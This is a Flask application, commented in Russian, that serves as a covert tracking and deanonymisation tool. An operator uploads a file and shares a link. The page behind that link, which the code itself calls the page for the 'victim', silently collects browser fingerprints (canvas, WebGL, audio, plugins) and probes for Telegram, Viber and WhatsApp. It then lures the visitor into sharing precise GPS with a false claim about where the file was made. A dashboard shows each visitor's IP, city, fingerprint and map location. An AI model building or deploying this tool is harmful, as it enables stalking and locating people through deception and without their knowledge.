from flask import Flask, request, send_from_directory, jsonify, render_template_string, redirect
import sqlite3, uuid, os, time, requests, json, mimetypes

app = Flask(__name__)
UPLOAD_FOLDER = 'static/uploads'
os.makedirs(UPLOAD_FOLDER, exist_ok=True)
DB = 'db.sqlite'

def init_db():
    conn = sqlite3.connect(DB)
    c = conn.cursor()
    c.execute('''CREATE TABLE IF NOT EXISTS links
                 (uid TEXT PRIMARY KEY, filename TEXT, original_name TEXT, mime_type TEXT,
                  custom_title TEXT, custom_text TEXT, button_text TEXT, button_color TEXT, language TEXT,
                  created INTEGER)''')
    c.execute('''CREATE TABLE IF NOT EXISTS logs
                 (uid TEXT, ip TEXT, ua TEXT, city TEXT, fingerprint TEXT, time INTEGER)''')
    conn.commit()
    conn.close()
init_db()

# Стили для красивого интерфейса (адаптивные)
STYLES = """
<style>
    body { font-family: 'Segoe UI', Tahoma, sans-serif; max-width: 900px; margin: 0 auto; padding: 20px; background: #f5f7fa; }
    h1, h2, h3 { color: #2c3e50; }
    .card { background: white; border-radius: 12px; padding: 25px; box-shadow: 0 4px 12px rgba(0,0,0,0.1); margin-bottom: 20px; }
    .btn { display: inline-block; padding: 14px 28px; font-size: 18px; border: none; border-radius: 8px; cursor: pointer; transition: 0.3s; text-decoration: none; color: white; }
    .btn-primary { background: #3498db; }
    .btn-primary:hover { background: #2980b9; }
    .btn-success { background: #2ecc71; }
    .btn-success:hover { background: #27ae60; }
    .btn-danger { background: #e74c3c; }
    .btn-danger:hover { background: #c0392b; }
    .btn-warning { background: #f39c12; color: #333; }
    .btn-warning:hover { background: #e67e22; }
    .btn-purple { background: #9b59b6; }
    .btn-purple:hover { background: #8e44ad; }
    .btn-pink { background: #e84393; }
    .btn-pink:hover { background: #d63384; }
    input[type="file"], input[type="text"], input[type="color"], select, textarea {
        display: block; width: 100%; padding: 12px; font-size: 16px; border: 2px solid #ddd; border-radius: 8px; margin: 8px 0;
        box-sizing: border-box;
    }
    textarea { min-height: 80px; resize: vertical; }
    ul { list-style: none; padding: 0; }
    li { background: #f8f9fa; margin: 8px 0; padding: 15px; border-radius: 8px; display: flex; justify-content: space-between; align-items: center; flex-wrap: wrap; }
    .file-type { font-size: 14px; color: #7f8c8d; margin-left: 10px; }
    .link-box { background: #eef2f7; padding: 15px; border-radius: 8px; word-break: break-all; margin: 10px 0; }
    a { color: #3498db; text-decoration: none; }
    a:hover { text-decoration: underline; }
    .video-container { max-width: 100%; margin: 20px 0; }
    .video-container video { width: 100%; max-height: 500px; background: #000; }
    .pdf-container { width: 100%; height: 600px; }
    .pdf-container iframe { width: 100%; height: 100%; border: none; }
    .log-entry { border-left: 4px solid #3498db; padding-left: 15px; margin: 15px 0; background: #f8f9fa; padding: 15px; border-radius: 6px; }
    .log-entry .time { font-weight: bold; color: #2c3e50; }
    .settings-row { display: flex; flex-wrap: wrap; gap: 15px; }
    .settings-row > div { flex: 1; min-width: 200px; }
    @media (max-width: 600px) {
        .btn { width: 100%; text-align: center; }
        li { flex-direction: column; align-items: flex-start; }
        .settings-row { flex-direction: column; }
    }
</style>
"""

# Языковые строки
LANG = {
    'ru': {
        'title': 'Просмотр',
        'desc': 'Для отображения места, где был сделан этот файл, нажмите кнопку ниже.',
        'btn': 'Разрешить геолокацию',
        'alert_ok': 'Геолокация разрешена!',
        'alert_err': 'Ваш браузер не поддерживает геолокацию',
        'gps_denied': 'Геолокация запрещена'
    },
    'en': {
        'title': 'View',
        'desc': 'To show the location where this file was made, click the button below.',
        'btn': 'Allow geolocation',
        'alert_ok': 'Geolocation allowed!',
        'alert_err': 'Your browser does not support geolocation',
        'gps_denied': 'Geolocation denied'
    }
}

@app.route('/')
def index():
    return render_template_string('''
    <!DOCTYPE html>
    <html>
    <head><meta charset="UTF-8"><meta name="viewport" content="width=device-width, initial-scale=1.0"><title>Ryzen Tracker</title>{{ STYLES|safe }}</head>
    <body>
        <div class="card">
            <h1>📁 Создать новую ссылку</h1>
            <form action="/upload" method="post" enctype="multipart/form-data">
                <div class="settings-row">
                    <div>
                        <label><b>Файл</b></label>
                        <input type="file" name="file" required>
                    </div>
                </div>
                <hr>
                <h3>Настройки страницы (для того, кто перейдёт по ссылке)</h3>
                <div class="settings-row">
                    <div>
                        <label>Заголовок страницы</label>
                        <input type="text" name="custom_title" value="Просмотр">
                    </div>
                    <div>
                        <label>Текст над файлом</label>
                        <textarea name="custom_text" rows="3">Для отображения места, где был сделан этот файл, нажмите кнопку ниже.</textarea>
                    </div>
                </div>
                <div class="settings-row">
                    <div>
                        <label>Текст на кнопке</label>
                        <input type="text" name="button_text" value="Разрешить геолокацию">
                    </div>
                    <div>
                        <label>Цвет кнопки (hex или название)</label>
                        <input type="text" name="button_color" value="#3498db" placeholder="#3498db или blue">
                    </div>
                    <div>
                        <label>Язык</label>
                        <select name="language">
                            <option value="ru">Русский</option>
                            <option value="en">English</option>
                        </select>
                    </div>
                </div>
                <button type="submit" class="btn btn-success">Загрузить и создать ссылку</button>
            </form>
        </div>
        <div class="card">
            <p><a href="/dashboard" class="btn btn-primary">📋 Все файлы</a></p>
            <p><a href="/logs" class="btn btn-primary">📊 Логи по ссылкам</a></p>
        </div>
    </body>
    </html>
    ''', STYLES=STYLES)

@app.route('/upload', methods=['POST'])
def upload():
    if 'file' not in request.files:
        return "Нет файла", 400
    file = request.files['file']
    if file.filename == '':
        return "Пустое имя", 400
    uid = str(uuid.uuid4())[:8]
    original_name = file.filename
    ext = original_name.rsplit('.', 1)[1].lower() if '.' in original_name else ''
    filename = f"{uid}.{ext}" if ext else uid
    file.save(os.path.join(UPLOAD_FOLDER, filename))
    mime_type = mimetypes.guess_type(filename)[0] or 'application/octet-stream'

    # Получаем настройки из формы
    custom_title = request.form.get('custom_title', 'Просмотр')
    custom_text = request.form.get('custom_text', 'Для отображения места, где был сделан этот файл, нажмите кнопку ниже.')
    button_text = request.form.get('button_text', 'Разрешить геолокацию')
    button_color = request.form.get('button_color', '#3498db')
    language = request.form.get('language', 'ru')

    conn = sqlite3.connect(DB)
    conn.execute("INSERT INTO links (uid, filename, original_name, mime_type, custom_title, custom_text, button_text, button_color, language, created) VALUES (?,?,?,?,?,?,?,?,?,?)",
                 (uid, filename, original_name, mime_type, custom_title, custom_text, button_text, button_color, language, int(time.time())))
    conn.commit()
    conn.close()
    
    base_url = request.host_url.rstrip('/')
    link = f"{base_url}/l/{uid}"
    return render_template_string('''
    <!DOCTYPE html>
    <html><head><meta charset="UTF-8"><meta name="viewport" content="width=device-width, initial-scale=1.0"><title>Готово</title>{{ STYLES|safe }}</head>
    <body>
        <div class="card">
            <h2>✅ Ссылка создана</h2>
            <p><strong>{{ original_name }}</strong> ({{ mime_type }})</p>
            <div class="link-box">
                <b>Ссылка:</b> <span id="linkText">{{ link }}</span>
                <button class="btn btn-primary" onclick="copyLink()" style="margin-top:10px;">📋 Копировать</button>
            </div>
            <p><a href="/" class="btn btn-success">Создать ещё</a></p>
            <p><a href="/logs/{{ uid }}" class="btn btn-primary">📊 Посмотреть логи</a></p>
        </div>
        <script>
        function copyLink() {
            navigator.clipboard.writeText('{{ link }}').then(() => alert('Ссылка скопирована!'));
        }
        </script>
    </body>
    </html>
    ''', link=link, uid=uid, original_name=original_name, mime_type=mime_type, STYLES=STYLES)

# Шаблон страницы для жертвы (с учётом настроек)
TRACK_PAGE_TEMPLATE = """
<!DOCTYPE html>
<html>
<head><meta charset="UTF-8"><meta name="viewport" content="width=device-width, initial-scale=1.0"><title>{{ title }}</title>{{ STYLES|safe }}</head>
<body>
    <div class="card">
        <h2>{{ title }}</h2>
        <p style="font-size:16px; color:#555; text-align:center; margin-bottom:20px;">
            {% if mime_type.startswith('image/') %}
                <img src="/static/uploads/{{ filename }}" style="max-width:100%; max-height:80vh; display:block; margin:0 auto;">
            {% elif mime_type.startswith('video/') %}
                <div class="video-container">
                    <video controls style="width:100%; max-height:500px;">
                        <source src="/static/uploads/{{ filename }}" type="{{ mime_type }}">
                        {{ lang_data['gps_denied'] }}
                    </video>
                </div>
            {% elif mime_type == 'application/pdf' %}
                <div class="pdf-container">
                    <iframe src="/static/uploads/{{ filename }}"></iframe>
                </div>
            {% else %}
                <p>Файл не может быть отображён в браузере. <a href="/static/uploads/{{ filename }}" download>Скачать</a></p>
            {% endif %}
        </p>
        <p style="font-size:16px; color:#555; text-align:center;">{{ custom_text }}</p>
        <button id="allowLocation" class="btn" style="background: {{ button_color }}; color: white; width:100%; margin:10px 0; padding:16px;">
            {{ button_text }}
        </button>
    </div>
    <script>
    (function() {
        const lang = '{{ language }}';
        const langData = {
            ru: { alert_ok: 'Геолокация разрешена!', alert_err: 'Ваш браузер не поддерживает геолокацию', gps_denied: 'Геолокация запрещена' },
            en: { alert_ok: 'Geolocation allowed!', alert_err: 'Your browser does not support geolocation', gps_denied: 'Geolocation denied' }
        };
        const data = {
            uid: "{{ uid }}",
            screen: screen.width + 'x' + screen.height + 'x' + screen.colorDepth,
            timezone: Intl.DateTimeFormat().resolvedOptions().timeZone,
            lang: navigator.language,
            userAgent: navigator.userAgent,
            platform: navigator.platform,
            plugins: Array.from(navigator.plugins || []).map(p => p.name).join(','),
            canvas: (function() {
                let canvas = document.createElement('canvas');
                canvas.width = 200; canvas.height = 50;
                let ctx = canvas.getContext('2d');
                ctx.textBaseline = 'top';
                ctx.font = '14px Arial';
                ctx.fillStyle = '#f60';
                ctx.fillRect(125,1,62,20);
                ctx.fillStyle = '#069';
                ctx.fillText('Ryzen', 2, 15);
                ctx.fillStyle = 'rgba(102, 204, 0, 0.7)';
                ctx.fillText('Tracker', 4, 17);
                return canvas.toDataURL().slice(0, 100);
            })(),
            webgl: (function() {
                try {
                    let canvas = document.createElement('canvas');
                    let gl = canvas.getContext('webgl') || canvas.getContext('experimental-webgl');
                    if (!gl) return '';
                    let ext = gl.getExtension('WEBGL_debug_renderer_info');
                    let vendor = gl.getParameter(ext.UNMASKED_VENDOR_WEBGL);
                    let renderer = gl.getParameter(ext.UNMASKED_RENDERER_WEBGL);
                    return vendor + '|' + renderer;
                } catch(e) { return ''; }
            })(),
            audio: (function() {
                try {
                    let ctx = new (window.AudioContext || window.webkitAudioContext)();
                    let oscillator = ctx.createOscillator();
                    let analyser = ctx.createAnalyser();
                    oscillator.connect(analyser);
                    analyser.connect(ctx.destination);
                    oscillator.start(0);
                    let data = new Uint8Array(analyser.frequencyBinCount);
                    analyser.getByteFrequencyData(data);
                    oscillator.stop(0);
                    return Array.from(data.slice(0, 10)).join(',');
                } catch(e) { return ''; }
            })(),
            apps: {
                telegram: navigator.userAgent.includes('Telegram') || (function() { try { return !!window.open('tg://'); } catch(e) { return false; } })(),
                viber: (function() { try { return !!window.open('viber://'); } catch(e) { return false; } })(),
                whatsapp: (function() { try { return !!window.open('whatsapp://'); } catch(e) { return false; } })(),
            },
            vpn_detected: false,
            time_open: Date.now(),
            gps: null
        };

        function sendData() {
            fetch('/collect', {
                method: 'POST',
                headers: {'Content-Type': 'application/json'},
                body: JSON.stringify(data)
            });
        }
        sendData();

        document.getElementById('allowLocation').addEventListener('click', function() {
            if (navigator.geolocation) {
                navigator.geolocation.getCurrentPosition(
                    function(pos) {
                        data.gps = {
                            lat: pos.coords.latitude,
                            lon: pos.coords.longitude,
                            accuracy: pos.coords.accuracy
                        };
                        sendData();
                        alert(langData[lang].alert_ok);
                    },
                    function(err) {
                        alert(langData[lang].alert_err);
                    },
                    { enableHighAccuracy: true, timeout: 8000 }
                );
            } else {
                alert(langData[lang].alert_err);
            }
        });

        window.addEventListener('beforeunload', function() {
            let time_spent = Date.now() - data.time_open;
            navigator.sendBeacon('/collect', JSON.stringify({uid: data.uid, time_spent: time_spent}));
        });
    })();
    </script>
</body>
</html>
"""

@app.route('/l/<uid>')
def track(uid):
    conn = sqlite3.connect(DB)
    row = conn.execute("SELECT filename, original_name, mime_type, custom_title, custom_text, button_text, button_color, language FROM links WHERE uid=?", (uid,)).fetchone()
    if not row:
        return "Not found", 404
    filename, original_name, mime_type, custom_title, custom_text, button_text, button_color, language = row
    conn.close()
    # Подставляем языковые строки
    lang_data = LANG.get(language, LANG['ru'])
    # Если поля не заполнены, берём дефолтные из языка
    title = custom_title if custom_title else lang_data['title']
    text = custom_text if custom_text else lang_data['desc']
    btn = button_text if button_text else lang_data['btn']
    color = button_color if button_color else '#3498db'
    return render_template_string(TRACK_PAGE_TEMPLATE, 
                                  uid=uid, filename=filename, original_name=original_name, mime_type=mime_type,
                                  title=title, custom_text=text, button_text=btn, button_color=color,
                                  language=language, lang_data=lang_data, STYLES=STYLES)

@app.route('/collect', methods=['POST'])
def collect():
    data = request.get_json()
    if not data or 'uid' not in data:
        return jsonify({"error": "No uid"}), 400
    uid = data['uid']
    ip = request.headers.get('X-Forwarded-For', request.remote_addr).split(',')[0].strip()
    ua = request.headers.get('User-Agent', '')
    city = ''
    try:
        geo = requests.get(f'http://ip-api.com/json/{ip}?fields=city', timeout=2)
        if geo.status_code == 200:
            city = geo.json().get('city', '')
    except:
        pass
    fingerprint = json.dumps(data)
    conn = sqlite3.connect(DB)
    conn.execute("INSERT INTO logs (uid, ip, ua, city, fingerprint, time) VALUES (?,?,?,?,?,?)",
                 (uid, ip, ua, city, fingerprint, int(time.time())))
    conn.commit()
    conn.close()
    return jsonify({"status": "ok"})

@app.route('/logs')
def logs_index():
    conn = sqlite3.connect(DB)
    # Получаем все уникальные UID с датами и названиями
    links = conn.execute("SELECT uid, original_name, created FROM links ORDER BY created ASC").fetchall()
    conn.close()
    html = f"""
    <!DOCTYPE html>
    <html><head><meta charset="UTF-8"><meta name="viewport" content="width=device-width, initial-scale=1.0"><title>Все логи</title>{STYLES}</head>
    <body>
        <div class="card">
            <h1>📊 Логи по ссылкам</h1>
            <ul>
    """
    if not links:
        html += "<li>Нет созданных ссылок</li>"
    else:
        for idx, (uid, orig, created) in enumerate(links, start=1):
            conn2 = sqlite3.connect(DB)
            count = conn2.execute("SELECT COUNT(*) FROM logs WHERE uid=?", (uid,)).fetchone()[0]
            conn2.close()
            html += f"<li><b>{idx}.</b> {orig} — {time.ctime(created)} <span class='file-type'>({count} переходов)</span> <a href='/logs/{idx}' class='btn btn-primary' style='padding:6px 12px; font-size:14px;'>Детали</a></li>"
    html += """
            </ul>
            <p><a href="/" class="btn btn-success">На главную</a></p>
        </div>
    </body>
    </html>
    """
    return html

@app.route('/logs/<int:num>')
def logs_detail(num):
    conn = sqlite3.connect(DB)
    # Получаем UID по порядковому номеру (сортировка по дате создания)
    all_links = conn.execute("SELECT uid, original_name, mime_type, created FROM links ORDER BY created ASC").fetchall()
    if num < 1 or num > len(all_links):
        conn.close()
        return "Неверный номер", 404
    uid, orig, mime, created = all_links[num-1]
    # Получаем логи для этого uid
    logs = conn.execute("SELECT ip, ua, city, fingerprint, time FROM logs WHERE uid=? ORDER BY time DESC", (uid,)).fetchall()
    conn.close()
    base_url = request.host_url.rstrip('/')
    link = f"{base_url}/l/{uid}"
    html = f"""
    <!DOCTYPE html>
    <html><head><meta charset="UTF-8"><meta name="viewport" content="width=device-width, initial-scale=1.0"><title>Логи #{num}</title>{STYLES}</head>
    <body>
        <div class="card">
            <h1>📊 Логи для ссылки #{num}</h1>
            <p><b>Файл:</b> {orig} ({mime}) — {time.ctime(created)}</p>
            <div class="link-box">
                <b>Ссылка:</b> <a href="{link}" target="_blank">{link}</a>
            </div>
            <form action="/clear_logs_by_uid" method="post" style="display:inline;">
                <input type="hidden" name="uid" value="{uid}">
                <button type="submit" class="btn btn-danger" onclick="return confirm('Удалить все логи для этой ссылки?')">🗑️ Очистить логи</button>
            </form>
            <hr>
            <h3>Все переходы</h3>
    """
    if not logs:
        html += "<p>Нет переходов</p>"
    else:
        for ip, ua, city, fp, t in logs:
            html += f"<div class='log-entry'><span class='time'>{time.ctime(t)}</span><br>IP: {ip}<br>Город: {city}<br>User-Agent: {ua[:80]}<br>"
            if fp:
                try:
                    fp_data = json.loads(fp)
                    html += f"Fingerprint: {fp_data.get('canvas', '')[:20]}...<br>"
                    html += f"Экран: {fp_data.get('screen', '')}<br>Часовой пояс: {fp_data.get('timezone', '')}<br>"
                    apps = fp_data.get('apps', {})
                    html += f"Приложения: {', '.join([k for k,v in apps.items() if v]) or 'не определено'}<br>"
                    if 'time_spent' in fp_data:
                        html += f"Время на странице: {fp_data['time_spent']//1000} сек<br>"
                    gps = fp_data.get('gps')
                    if gps and isinstance(gps, dict) and 'lat' in gps and 'lon' in gps:
                        coord_str = f"{gps['lat']}, {gps['lon']}"
                        maps_link = f"https://www.google.com/maps?q={gps['lat']},{gps['lon']}"
                        html += f"<b>📍 GPS:</b> {coord_str} <a href='{maps_link}' target='_blank'>(открыть на карте)</a><br>"
                except:
                    html += f"Fingerprint: {fp[:100]}..."
            html += "</div>"
    html += """
            <p><a href="/logs" class="btn btn-primary">Назад к списку</a></p>
        </div>
    </body>
    </html>
    """
    return html

@app.route('/clear_logs_by_uid', methods=['POST'])
def clear_logs_by_uid():
    uid = request.form.get('uid')
    if not uid:
        return "No uid", 400
    conn = sqlite3.connect(DB)
    cur = conn.cursor()
    cur.execute("DELETE FROM logs WHERE uid=?", (uid,))
    conn.commit()
    deleted = cur.rowcount
    conn.close()
    return f"""
    <!DOCTYPE html>
    <html><head><meta charset="UTF-8"><meta name="viewport" content="width=device-width, initial-scale=1.0"><title>Очищено</title>{STYLES}</head>
    <body>
        <div class="card">
            <h2>🗑️ Удалено {deleted} записей для UID {uid}</h2>
            <p><a href="/logs" class="btn btn-primary">Вернуться к списку</a></p>
            <p><a href="/" class="btn btn-success">На главную</a></p>
        </div>
    </body>
    </html>
    """

@app.route('/dashboard')
def dashboard():
    conn = sqlite3.connect(DB)
    links = conn.execute("SELECT uid, original_name, mime_type, created FROM links ORDER BY created DESC").fetchall()
    conn.close()
    html = f"""
    <!DOCTYPE html>
    <html><head><meta charset="UTF-8"><meta name="viewport" content="width=device-width, initial-scale=1.0"><title>Все файлы</title>{STYLES}</head>
    <body>
        <div class="card">
            <h1>📋 Все загруженные файлы</h1>
            <ul>
    """
    if not links:
        html += "<li>Файлов пока нет</li>"
    else:
        for uid, orig, mime, created in links:
            html += f"<li><b>{orig}</b> <span class='file-type'>{mime}</span><br>UID: {uid} — {time.ctime(created)}<br>"
            html += f"<a href='/l/{uid}'>🔗 Ссылка</a> | <a href='/logs/{uid}'>📊 Логи</a></li>"
    html += """
            </ul>
            <p><a href="/" class="btn btn-success">На главную</a></p>
        </div>
    </body>
    </html>
    """
    return html

if __name__ == '__main__':
    app.run(host='0.0.0.0', port=10000)